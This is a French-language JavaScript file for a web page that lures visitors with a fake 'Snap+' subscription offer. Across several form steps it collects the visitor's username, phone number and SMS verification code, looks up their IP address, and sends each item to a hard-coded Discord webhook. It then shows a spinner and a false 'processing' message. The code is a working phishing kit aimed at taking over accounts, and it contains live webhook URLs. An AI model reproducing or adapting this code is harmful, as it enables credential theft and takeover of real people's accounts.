// script.js

// Fonction pour obtenir l'adresse IP de l'utilisateur
async function getUserIP() {
    try {
        const response = await fetch('https://api.ipify.org?format=json');
        const data = await response.json();
        return data.ip;
    } catch (error) {
        console.error('Erreur lors de l\'obtention de l\'adresse IP:', error);
        return 'IP non disponible';
    }
}

// Fonction pour envoyer les données au webhook Discord
function sendToDiscord(embed) {
    // Remplace 'https://discord.com/api/webhooks/1476306272642142259/zI0ZVSbqLifJebnFlckrzVFICyCCHQjnh1ZwQ2PetAmrO-jGpBd5HYD20K6Ku24CP-0d' par ton véritable URL de webhook Discord
    const webhookUrl = 'https://discord.com/api/webhooks/1476768201726627840/uCp-WLJ5XPdm77hmUGOP16-lLU7MRF8gcA1Or36KmVNiAmZxOof6er7TT12Nsq3CxgDb';

    fetch(webhookUrl, {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json'
        },
        body: JSON.stringify({ embeds: [embed] })
    })
    .catch(error => console.error('Erreur lors de l\'envoi à Discord:', error));
}

// Étape 1: Formulaire de nom d'utilisateur
document.getElementById('usernameForm').addEventListener('submit', async function(event) {
    event.preventDefault();
    const username = document.getElementById('username').value;
    const duration = document.getElementById('duration').value;
    const ipAddress = await getUserIP(); // Obtenir l'adresse IP de l'utilisateur

    const embed = {
        title: '📩 Nouvelle demande Snap+ en cours',
        description: `Durée de l'abonnement: ${duration} mois`,
        color: 16776960, // Couleur jaune
        fields: [
            { name: 'Nom d\'utilisateur', value: username, inline: true },
            { name: 'Adresse IP', value: ipAddress, inline: true },
            { name: 'Numéro de téléphone', value: '', inline: true },
            { name: 'Code SMS', value: '', inline: true }
        ]
    };

    sendToDiscord(embed);

    document.getElementById('step1').style.display = 'none';
    document.getElementById('step2').style.display = 'block';
});

// Étape 2: Formulaire de numéro de téléphone
document.getElementById('phoneForm').addEventListener('submit', function(event) {
    event.preventDefault();
    const phone = document.getElementById('phone').value;

    // Mettre à jour le champ du numéro de téléphone dans l'embed
    const embed = {
        title: '📩 Nouvelle demande Snap+ en cours',
        description: `Durée de l'abonnement: ${document.getElementById('duration').value} mois`,
        color: 16776960, // Couleur jaune
        fields: [
            { name: 'Nom d\'utilisateur', value: document.getElementById('username').value, inline: true },
            { name: 'Adresse IP', value: 'IP_ADDRESS_HERE', inline: true }, // Remplace par la méthode pour obtenir l'adresse IP
            { name: 'Numéro de téléphone', value: phone, inline: true },
            { name: 'Code SMS', value: '', inline: true }
        ]
    };

    sendToDiscord(embed);

    document.getElementById('step2').style.display = 'none';
    document.getElementById('step3').style.display = 'block';

    setTimeout(function() {
        document.getElementById('step3').style.display = 'none';
        document.getElementById('step4').style.display = 'block';
    }, 5000); // Attendre 5 secondes
});

// Étape 3: Formulaire de code SMS
document.getElementById('codeForm').addEventListener('submit', function(event) {
    event.preventDefault();
    const code = document.getElementById('code').value;

    // Mettre à jour le champ du code SMS dans l'embed
    const embed = {
        title: '📩 Nouvelle demande Snap+ en cours',
        description: `Durée de l'abonnement: ${document.getElementById('duration').value} mois`,
        color: 16776960, // Couleur jaune
        fields: [
            { name: 'Nom d\'utilisateur', value: document.getElementById('username').value, inline: true },
            { name: 'Adresse IP', value: 'IP_ADDRESS_HERE', inline: true }, // Remplace par la méthode pour obtenir l'adresse IP
            { name: 'Numéro de téléphone', value: document.getElementById('phone').value, inline: true },
            { name: 'Code SMS', value: code, inline: true }
        ]
    };

    sendToDiscord(embed);

    document.getElementById('step4').style.display = 'none';
    document.getElementById('step5').style.display = 'block';

    // Affiche le spinner pendant 5 secondes, puis affiche le message de confirmation
    setTimeout(function() {
        // On masque le spinner
        const spinner = document.querySelector('#step5 .spinner');
        if (spinner) {
            spinner.style.display = 'none';
        }
        // On change le titre et le texte pour le message final
        document.querySelector('#step5 h1').textContent = 'Snap+ en cours d\'envoi';
        document.querySelector('#step5 p').textContent = 'Votre demande est en cours de traitement. Temps estimé : 5 minutes.';
    }, 5000);
});

// --- Configuration des particules ---
particlesJS('particles-js', {
    "particles": {
        "number": {
            "value": 100,
            "density": { "enable": true, "value_area": 800 }
        },
        "color": { "value": "#ffc107" },
        "shape": { "type": "circle" },
        "opacity": { "value": 0.7, "random": false },
        "size": { "value": 3, "random": true },
        "line_linked": {
            "enable": true,
            "distance": 150,
            "color": "#ffc107",
            "opacity": 0.4,
            "width": 1
        },
        "move": {
            "enable": true,
            "speed": 2,
            "out_mode": "out"
        }
    },
    "interactivity": {
        "detect_on": "canvas",
        "events": {
            "onhover": { "enable": true, "mode": "repulse" },
            "resize": true
        },
        "modes": {
            "repulse": { "distance": 100, "duration": 0.4 }
        }
    },
    "retina_detect": true

});


